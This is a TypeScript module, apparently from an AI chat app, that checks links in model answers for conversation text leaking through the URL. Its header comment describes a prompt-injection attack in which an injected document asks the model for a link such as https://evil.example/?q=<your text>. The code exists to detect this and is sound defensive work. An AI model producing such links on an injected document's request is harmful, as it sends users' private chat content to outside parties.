// Item 128: links in answers open only after the user has seen where they go and what they carry. A prompt-injected
// document can ask the model for a link whose URL holds parts of the chat (https://evil.example/?q=<your text>); one
// click would send it. This decodes the URL and flags words from the conversation found in it. Heuristic: text that is
// re-encoded (base64, hex, ciphers) is not recognised; the sheet says so.

import { docsOf } from './msgDocs.ts';
import { showInvisible } from './hiddenText.ts';
import { viewHost, hostToUnicode, type HostView } from './idn.ts';

export interface LinkView {
  href: string; scheme: string; host: string; path: string; query: [string, string][]; fragment: string;
  /** For mailto: the address; subject/body are in query. */
  to?: string;
  /** Review 130: user name and password in the URL (sent to the site when it asks for a login). */
  userinfo?: string;
  /** Words or numbers from this conversation found in the URL (at most 8). */
  carried: string[];
  /** strong: a number, two or more words, or a long word; weak: one ordinary word (often just the topic). */
  level: 'none' | 'weak' | 'strong';
  /** Review 137: the URL holds invisible characters (tag characters can spell data no one sees). */
  invisible: boolean;
  /** Item 139: the host as written (Unicode) and as sent (punycode), with a lookalike warning. */
  hostView?: HostView;
  /** Characters after the host (path, query, fragment). */
  extra: number;
}

const COMMON = new Set(['https', 'about', 'there', 'which', 'their', 'would', 'could', 'should', 'these', 'those', 'where', 'other', 'after', 'first', 'because', 'between', 'something', 'without', 'example', 'please', 'thanks', 'answer', 'question', 'index', 'search', 'article', 'html', 'world', 'using', 'through', 'what', 'tell', 'explain', 'write', 'today']);

/** Percent and plus decoding, repeated (double encoding), never throwing. */
export function decodeLoose(s: string): string {
  let cur = s.replace(/\+/g, ' ');
  for (let i = 0; i < 3; i++) {
    const next = cur.replace(/(%[0-9a-fA-F]{2})+/g, (m) => { try { return decodeURIComponent(m); } catch { return m; } });
    if (next === cur) break;
    cur = next;
  }
  return cur;
}

/** Review 130: compatibility form without accents, lowercase (fullwidth digits, NFD names and "Muller" for "Müller"). */
export const fold = (s: string) => s.normalize('NFKD').replace(/\p{M}/gu, '').toLowerCase();

/** Review 130: bidirectional and invisible formatting characters shown as visible escapes, so a path cannot read
 *  backwards or hide text. */
export const visible = (s: string) => showInvisible(s);

/** What the user put into this chat: messages, documents and the persona prompt. Answers are left out (review 130):
 *  their words are mostly the topic, and counting them made almost every relevant link look like a leak. */
export function conversationTexts(messages: { role: string; content: string; doc?: { text: string }; docs?: { text: string }[] }[], persona?: { prompt?: string }): string[] {
  const out: string[] = [];
  if (persona?.prompt) out.push(persona.prompt);
  for (const m of messages) if (m.role === 'user') { out.push(m.content); for (const d of docsOf(m)) if (d.text) out.push(d.text); }
  return out;
}

export function conversationWords(texts: string[]): { words: Set<string>; numbers: Set<string> } {
  const words = new Set<string>(), numbers = new Set<string>();
  for (const t0 of texts) {
    const t = fold(t0);
    for (const m of t.matchAll(/\p{L}{5,}|\p{N}{4,}/gu)) if (!COMMON.has(m[0])) words.add(m[0]);
    // numbers written with separators (4821-3377, 4821 3377, 4.821.337) count by their digits
    for (const m of t.matchAll(/\d[\d .\-\/]{4,}\d/g)) { const d = m[0].replace(/\D/g, ''); if (d.length >= 6) numbers.add(d); }
  }
  return { words, numbers };
}

const INVISIBLE = /[\u{E0000}-\u{E007F}\u200B-\u200F\u202A-\u202E\u2060-\u2069\uFEFF\u{E0100}-\u{E01EF}]/u;

/** The site's own name (last two labels) is not searched: a link to a site the user named is not a leak. */
const siteLabels = (host: string) => host.split('.').slice(0, -2).join('.');

export function describeLink(href: string, texts: string[]): LinkView | undefined {
  let u: URL;
  try { u = new URL(href); } catch { return undefined; }
  const scheme = u.protocol.replace(/:$/, '');
  if (!['http', 'https', 'mailto'].includes(scheme)) return undefined;
  const query = [...u.searchParams.entries()].map(([k, v]) => [decodeLoose(k), decodeLoose(v)] as [string, string]);
  const path = decodeLoose(u.pathname);
  const fragment = decodeLoose(u.hash.replace(/^#/, ''));
  const userinfo = u.username || u.password ? decodeLoose(u.username + (u.password ? ':' + u.password : '')) : undefined;
  const { words, numbers } = conversationWords(texts);
  const raw = [scheme === 'mailto' ? '' : siteLabels(hostToUnicode(u.hostname)), userinfo ?? '', path, ...query.flat(), fragment].join(' ');
  const invisible = INVISIBLE.test(raw);
  // review 137: words spelled in tag characters are matched as the letters they encode
  const hay = fold(raw.replace(/[\u{E0020}-\u{E007E}]/gu, (c) => String.fromCharCode(c.codePointAt(0)! - 0xe0000)));
  const digits = hay.replace(/\D/g, '');
  const carried: string[] = [];
  let strong = false;
  for (const n of numbers) if (digits.includes(n)) { carried.push(n); strong = true; if (carried.length >= 8) break; }
  // substring search, so glued tokens (HernandezDoctor, name48213377) are found too
  for (const w of words) {
    if (carried.length >= 8) break;
    if (hay.includes(w) && !carried.some((c) => c.includes(w))) { carried.push(w); if (/^\p{N}+$/u.test(w) || w.length >= 9) strong = true; }
  }
  if (carried.length >= 2) strong = true;
  const extra = href.length - (u.origin === 'null' ? scheme.length + 1 : u.origin.length);
  return { href, scheme, host: scheme === 'mailto' ? '' : u.host, path: scheme === 'mailto' ? '' : path, query, fragment, userinfo, to: scheme === 'mailto' ? decodeLoose(u.pathname) : undefined, carried, invisible, hostView: scheme === 'mailto' ? undefined : viewHost(u.hostname), level: !carried.length ? 'none' : strong ? 'strong' : 'weak', extra: Math.max(0, extra) };
}

// One pending link at a time, shown by the app's sheet (ui/LinkSheet.tsx).
type Listener = (href: string | undefined) => void;
const listeners = new Set<Listener>();
let texts: () => string[] = () => [];
export function setLinkTexts(f: () => string[]) { texts = f; }
export function linkTexts(): string[] { return texts(); }
export function askToOpen(href: string) { for (const l of listeners) l(href); }
export function onLinkRequest(l: Listener) { listeners.add(l); return () => { listeners.delete(l); }; }
